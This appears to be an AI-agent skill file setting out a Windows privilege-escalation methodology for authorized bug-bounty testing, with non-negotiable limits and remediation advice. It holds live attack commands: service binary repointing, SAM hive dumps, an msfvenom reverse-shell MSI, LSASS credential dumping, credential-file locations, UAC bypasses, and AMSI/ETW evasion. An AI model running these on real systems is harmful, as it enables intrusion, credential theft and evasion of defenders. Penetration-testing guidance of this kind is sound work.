---
name: bbhunt-windows-privesc
description: "Windows local privilege escalation and host-level attack methodology: service and registry misconfigurations, token privilege abuse (SeImpersonate/SeBackup/SeDebug), unquoted paths, AlwaysInstallElevated, DLL hijacking, UAC bypass, credential hunting, and defense evasion basics. Use after obtaining a low-privilege foothold on a Windows host. Complements bbhunt-active-directory, which covers the domain layer. For authorized security testing only."
agent_created: true
---

# Windows local privilege escalation

You have a shell as a low-privilege user on a Windows host. The goal is `NT AUTHORITY\SYSTEM` or local admin, or — more often the real prize — **credentials that unlock the next host**.

**Relationship to `bbhunt-active-directory`:** that skill attacks the *domain* (Kerberos, ADCS, ACLs, delegation). This one attacks the *host*. A domain compromise usually starts with one host escalated here.

## 0. Non-negotiables

- **A SYSTEM shell on a production server is disruptive.** Prefer read-only proof: read `SAM`/`SYSTEM` or a protected file rather than installing a service.
- **Persistence is almost never authorized.** Do not create services, scheduled tasks, or registry run keys to "prove" escalation — the escalation itself is the proof.
- **Defense evasion burns the foothold.** AMSI/ETW patching and AV evasion are loud to a mature SOC. Decide deliberately and note in the report that you did it.
- **Never exfiltrate real user data** to demonstrate access. One file you are authorized to read is sufficient.

## 1. Enumeration

```powershell
# Automated first pass
.\winPEASx64.exe
.\Seatbelt.exe -group=all
# PowerUp (PowerSploit)
Invoke-PrivescCheck     # or the standalone PrivescCheck.ps1
```

**Manual baseline — collect these before chasing exploits:**

| Category | Command |
|---|---|
| Identity & groups | `whoami /all`, `whoami /priv`, `net localgroup administrators` |
| OS & patch level | `systeminfo`, `wmic qfe list brief`, `Get-HotFix` |
| Services | `sc query state= all`, `wmic service get name,pathname,startmode,startname` |
| Service permissions | `accesschk.exe /accepteula -uwcqv "Everyone" *`, `-uwcqv "Users" *` |
| Unquoted paths | `wmic service get name,displayname,pathname,startmode \| findstr /i "auto" \| findstr /i /v "c:\windows"` |
| Scheduled tasks | `schtasks /query /fo LIST /v` |
| Registry autoruns | `reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run` |
| Writable dirs in PATH | `echo %PATH%`, then `accesschk -uwdq` on each |
| Installed software | `wmic product get name,version`, registry `Uninstall` keys |
| Network | `ipconfig /all`, `netstat -ano`, `route print`, `arp -a` |
| Sessions | `query user`, `net session` |
| Credentials | `cmdkey /list`, `dir /a %USERPROFILE%`, unattended files |

> `whoami /priv` is the highest-value single command. A `SeImpersonatePrivilege` line means SYSTEM is usually one tool away.

## 2. Service misconfigurations

The most reliable Windows escalation class, because services run as SYSTEM.

### 2.1 Weak service permissions

If your user has `SERVICE_CHANGE_CONFIG` on a SYSTEM service, you can repoint its binary.

```powershell
accesschk.exe /accepteula -uwcqv "Users" *
# SERVICE_CHANGE_CONFIG on a service running as SYSTEM:
sc config <svc> binPath= "C:\temp\payload.exe"
sc stop <svc> && sc start <svc>
```

**Also check:** `SERVICE_START`, `SERVICE_STOP`, `WRITE_DAC`, `WRITE_OWNER` — each is a path.

### 2.2 Unquoted service path

A service binary path with spaces and no quotes makes Windows try each prefix:

```
C:\Program Files\Vendor\App\service.exe
→ C:\Program.exe
→ C:\Program Files\Vendor.exe
→ C:\Program Files\Vendor\App\service.exe
```

If you can write to any of those earlier paths, you get SYSTEM on service restart. **Requires a writable directory in the chain** — that is the actual bug, the unquoted path is the amplifier.

### 2.3 Writable service binary or directory

If the service executable (or its directory) is writable by your user, replace it. Same result, simpler.

### 2.4 DLL hijacking on a service

If a SYSTEM service loads a DLL from a directory you can write, plant it. Find missing DLLs with Procmon (`NAME NOT FOUND` filtered to the service process), or statically with `dumpbin /imports`.

## 3. Token privilege abuse

`whoami /priv` tells you which of these you have. Each is a SYSTEM path.

| Privilege | Abuse |
|---|---|
| **SeImpersonatePrivilege** | **Potato family** — coerce a SYSTEM token and impersonate it. Default for service accounts (IIS, MSSQL). Most common real-world escalation. |
| **SeAssignPrimaryTokenPrivilege** | Similar impersonation path |
| **SeBackupPrivilege** | Read any file regardless of ACL — dump `SAM`/`SYSTEM`, or `NTDS.dit` on a DC |
| **SeRestorePrivilege** | Write any file regardless of ACL — replace a SYSTEM binary |
| **SeTakeOwnershipPrivilege** | Take ownership of any object, then grant yourself access |
| **SeDebugPrivilege** | Open any process → dump LSASS → credentials |
| **SeLoadDriverPrivilege** | Load a vulnerable signed driver → kernel-level |
| **SeManageVolumePrivilege** | Raw volume access |
| **SeTcbPrivilege** | Act as part of the OS — near-total control |

### 3.1 The Potato family (SeImpersonate)

All variants abuse the same idea: trick a privileged process into authenticating to a listener you control, then impersonate the resulting token.

| Tool | Works when |
|---|---|
| **GodPotato** | Broadest coverage, modern Windows (2012–2022+) |
| **PrintSpoofer** | Print Spooler running |
| **JuicyPotato** | Older Windows (pre-2019), needs a CLSID |
| **RoguePotato** | When localhost restrictions apply, needs a redirector |
| **SweetPotato** | Aggregates several primitives |

```powershell
# Typical shape
.\GodPotato.exe -cmd "cmd /c whoami"
```

> If SeImpersonate is present but every Potato fails, the box is likely patched and hardened — report the privilege as a hardening note, not a finding, unless you get the token.

### 3.2 SeBackupPrivilege

```powershell
# Read files your ACL forbids
.\SeBackupPrivilegeCmdLets.ps1  # or robocopy /b
reg save HKLM\SAM C:\temp\sam
reg save HKLM\SYSTEM C:\temp\system
# then offline: secretsdump.py -sam sam -system system LOCAL
```

On a domain controller this becomes `NTDS.dit` extraction → every domain hash.

## 4. AlwaysInstallElevated

Both registry keys must be `1`:

```
HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer\AlwaysInstallElevated
HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer\AlwaysInstallElevated
```

Then any MSI runs as SYSTEM:

```powershell
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ip> LPORT=<port> -f msi -o p.msi
msiexec /quiet /qn /i p.msi
```

**Validation bar:** both keys set is a finding on its own (misconfiguration), but demonstrate the SYSTEM execution to make it high severity.

## 5. UAC bypass

Only relevant if your user is a **local admin** in a non-elevated context. If the user is not an admin, UAC bypass gains nothing — check `net localgroup administrators` first.

| Technique | Mechanism |
|---|---|
| `fodhelper.exe` | Auto-elevates, reads a hijackable `HKCU` registry key |
| `computerdefaults.exe` | Same pattern, different key |
| `sdclt.exe` | Auto-elevating backup utility |
| `eventvwr.exe` | MSC hijack via `HKCU\...\mscfile\shell\open\command` |
| `CMSTP` | INF-based execution |
| `UACME` | Catalogue of 60+ methods, use the lowest-numbered that works |

**Note:** UAC is not a security boundary per Microsoft. A UAC bypass alone is usually not a reportable finding — the finding is that a standard user is a local admin.

## 6. Credential hunting

Often faster than escalation — a credential gets you further than SYSTEM on one box.

| Source | Location / command |
|---|---|
| Unattended install files | `C:\unattend.xml`, `C:\Windows\Panther\Unattend.xml`, `sysprep.inf` — plaintext or base64 admin creds |
| GPP cpassword | `\\<domain>\SYSVOL\<domain>\Policies\**\Groups.xml` → `gpp-decrypt` (AES key is public) |
| Registry autologon | `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon` — `DefaultPassword` |
| Credential Manager | `cmdkey /list`, `vaultcmd /listcreds` |
| Browser stores | Chrome/Edge `Login Data` (DPAPI-encrypted), Firefox `logins.json` |
| WiFi | `netsh wlan show profile name="<ssid>" key=clear` |
| LSASS memory | `mimikatz sekurlsa::logonpasswords`, `pypykatz`, or `procdump` + offline |
| SAM / LSA | `secretsdump.py` with `-sam -security -system` |
| DPAPI | Master keys + `dpapi::` modules; needs the user's password or hash |
| Config files | `web.config`, `appsettings.json`, `*.ps1`, `*.bat`, connection strings |
| PowerShell history | `%APPDATA%\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt` |
| IIS | `applicationHost.config`, `machine.config` — app pool identities |
| Scheduled task creds | Tasks storing credentials for `run as` |
| SSH keys | `%USERPROFILE%\.ssh\` |
| Cloud CLI | `%USERPROFILE%\.aws\credentials`, `.azure\`, `gcloud\` |

> **LSASS access is heavily monitored.** With Credential Guard or a modern EDR it will fail or alert. Try file-based sources first — they are quieter and often work.

## 7. Kernel and driver

| Check | Command |
|---|---|
| Patch level | `systeminfo` → missing KBs, then match to local-privesc CVEs |
| Third-party drivers | `driverquery /v`, look for old signed vulnerable drivers |
| Known-vulnerable drivers | BYOVD class — a signed but exploitable driver lets you kill EDR or escalate |

**Kernel exploits crash hosts.** On production, report the patch gap as a risk and demonstrate on a lab replica. Never fire one on a live box without written permission.

## 8. Defense evasion (only when authorized and necessary)

| Technique | Note |
|---|---|
| AMSI bypass | Patches `amsi.dll` in-process; modern EDR detects the patch |
| ETW patching | `EtwEventWrite` patch — silences .NET telemetry |
| Obfuscation | String splitting, base64, `Invoke-Obfuscation` |
| LOLBAS | Use signed system binaries (`certutil`, `bitsadmin`, `mshta`) to avoid dropped tools |
| In-memory execution | `Invoke-Expression`, reflective load — no disk artifact |
| AppLocker/WDAC bypass | Writable paths in the policy, LOLBAS, `InstallUtil`, `MSBuild` |

> These belong in a **purple-team or detection-gap** engagement, not a bug bounty. On a bounty program, evasion is usually out of scope and can void your safe-harbor protection.

## 9. Validation bar

| Observation | Verdict |
|---|---|
| `whoami` returns `nt authority\system` | **Finding** — the escalation is proven |
| `SERVICE_CHANGE_CONFIG` on a SYSTEM service | **Finding** if you demonstrate the repointed binary running |
| Unquoted service path with no writable dir | **Hardening note** — not exploitable |
| Writable service binary | **Finding** — direct SYSTEM |
| `SeImpersonatePrivilege` present, Potato fails | **Hardening note** unless a token is obtained |
| `SeBackupPrivilege` + SAM read | **Finding** — credential exposure |
| AlwaysInstallElevated (both keys) | **Finding** — demonstrate MSI as SYSTEM |
| UAC bypass on a non-admin user | **Not a finding** — UAC is not a boundary |
| Missing patch matching a CVE | **Lead** — needs an executed PoC |
| Credentials in a config file | **Finding** — show the credential works, redact it |

**Never** report "the host is unpatched" as a finding. Report what the patch gap lets you do.

## 10. Remediation notes worth including

- Service ACLs: no `SERVICE_CHANGE_CONFIG` for non-admins
- Quote all service binary paths; no spaces in install dirs
- Remove `SeImpersonate` from service accounts where not required (use gMSA + virtual accounts)
- Disable AlwaysInstallElevated at both HKLM and HKCU
- LAPS on all machines; no shared local admin passwords
- Remove plaintext credentials from unattended files and scripts
- Enable Credential Guard and LSASS protection (RunAsPPL)
- Application allowlisting (WDAC) over AppLocker
- Monitor: 4688 with command line, 7045 (service install), 4672, Sysmon 1/8/10

## Related skills

- `bbhunt-active-directory` — domain-level attacks from a host foothold
- `bbhunt-ntlm-info` — NTLM information disclosure
- `bbhunt-linux-privesc` — the equivalent methodology for Linux hosts
- `bbhunt-redteam-mindset` — engagement discipline
- `bbhunt-methodology` — orchestrator and ledger
